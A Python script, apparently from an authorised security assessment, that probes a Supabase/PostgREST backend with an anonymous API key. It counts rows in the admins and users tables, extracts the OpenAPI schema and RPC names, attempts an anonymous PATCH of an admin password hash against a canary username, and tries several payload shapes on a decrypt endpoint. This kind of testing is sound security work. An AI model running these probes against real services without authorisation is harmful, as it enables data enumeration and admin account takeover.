"""二期匿名聚焦跟进 B：行数计数、PostgREST schema 面、admins UPDATE 语义、解密入参迭代。

全程合成输入；证据只保留 schema 元数据（表名/列名/类型/RPC 签名）与结构，不含任何行值。
"""
from __future__ import annotations

import json
import secrets
import urllib.error
import urllib.parse
import urllib.request

from ke_round2_lib import (
    APP_ID, APP_MOMA, ProbeClient, envelope_key, extract_anon_apikey,
    redact_headers, redact_url,
)

VIEWPOINT = "office-workstation (viewpoint B; anonymous plane, focused follow-up B)"
CANARY_ADMIN = "round2_canary_admin_20261123"


def main() -> int:
    apikey = extract_anon_apikey()
    supa = f"{APP_MOMA}/falcon/supabase-volc/{APP_ID}/rest/v1"
    cli = ProbeClient(VIEWPOINT)
    findings: dict[str, object] = {}
    anon_h = {"apikey": apikey}

    # ---------- 1. 总行数（limit=0 不返回任何行，只取 Content-Range） ----------
    for table in ("admins", "prompts", "usage_logs", "users", "policy_news", "new_buildings"):
        url = f"{supa}/{table}?select=id&limit=0"
        req = urllib.request.Request(url, headers={
            "User-Agent": "Mozilla/5.0", "apikey": apikey,
            "Accept": "application/json", "Prefer": "count=exact"})
        try:
            with urllib.request.urlopen(req, timeout=20) as r:
                raw = r.read()
                status, hdrs = r.status, dict(r.headers)
        except urllib.error.HTTPError as e:
            raw = e.read()
            status, hdrs = e.code, dict(e.headers or {})
        rec = {"item": f"KE21-count-exact-{table}", "method": "GET", "url": redact_url(url),
               "http": status, "content_range": hdrs.get("Content-Range", ""),
               "body_len": len(raw), "response_headers": redact_headers(hdrs)}
        cli.ledger.append(rec)
        findings.setdefault("table_counts", {})[table] = {"http": status,
                                                           "content_range": hdrs.get("Content-Range", "")}

    # ---------- 2. PostgREST 根 OpenAPI：仅保留 schema 元数据 ----------
    root_url = f"{supa}/"
    req = urllib.request.Request(root_url, headers={"User-Agent": "Mozilla/5.0", "apikey": apikey})
    try:
        with urllib.request.urlopen(req, timeout=25) as r:
            spec_raw = r.read()
            status = r.status
    except urllib.error.HTTPError as e:
        spec_raw = e.read()
        status = e.code
    schema_meta: dict[str, object] = {"http": status, "body_len": len(spec_raw)}
    try:
        spec = json.loads(spec_raw.decode("utf-8"))
        defs = spec.get("definitions", {})
        schema_meta["openapi_title"] = spec.get("info", {}).get("title", "")
        schema_meta["table_count"] = len(defs)
        schema_meta["tables"] = {
            name: {"columns": {c: p.get("format") or p.get("type") for c, p in
                               (body.get("properties", {}) if isinstance(body, dict) else {}).items()}}
            for name, body in defs.items()
        }
        paths = spec.get("paths", {})
        rpc_names = sorted(p.split("/rpc/")[1] for p in paths if "/rpc/" in p)
        schema_meta["rpc_count"] = len(rpc_names)
        schema_meta["rpc_names"] = rpc_names
    except Exception as exc:  # noqa: BLE001
        schema_meta["parse_error"] = type(exc).__name__
    findings["postgrest_schema"] = schema_meta
    cli.ledger.append({"item": "KE21-postgrest-root-openapi", "method": "GET",
                      "url": redact_url(root_url), "http": status,
                      "body_len": len(spec_raw), "metadata_only": True})

    # ---------- 3. admins UPDATE 命令级语义（保证零匹配，不触真实行） ----------
    import hashlib
    fake_hash = hashlib.sha256(b"round2-synthetic-not-a-real-password").hexdigest()
    cli.request("KE21-admins-update-zero-match-canary", "PATCH",
                f"{supa}/admins?username=eq.{urllib.parse.quote(CANARY_ADMIN)}",
                headers={**anon_h, "Content-Type": "application/json",
                         "Prefer": "return=representation"},
                body=json.dumps({"password_hash": fake_hash}).encode())

    # ---------- 4. 解密接口入参迭代（全部合成密文，最多 3 次形态） ----------
    decrypt_url = f"{APP_MOMA}/falcon/supabase-crypto/decrypt"
    nonce = secrets.token_bytes(12)
    blob = (nonce + secrets.token_bytes(32)).hex()
    envelope = "\\x" + blob
    shapes = [
        {"chat_id": APP_ID, "table_name": "prompts",
         "rows": {"content": envelope}, "columns": None},
        {"chat_id": APP_ID, "table_name": "prompts",
         "rows": {"data": [envelope]}, "columns": None},
        {"chat_id": APP_ID, "table_name": "prompts",
         "rows": {"rows": [envelope]}, "columns": ["content"]},
    ]
    for i, payload in enumerate(shapes, 1):
        cli.post(f"KE25-decrypt-shape-try{i}", decrypt_url,
                 json.dumps(payload).encode(),
                 headers={"Content-Type": "application/json",
                          "X-Envelope-Key": envelope_key()})

    path = cli.save("round2-anon-followup-b-2026-11-23.json", "M1-KE21/KE25-followup-b", findings)
    print(json.dumps({"evidence": str(path), "requests": len(cli.ledger)}, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
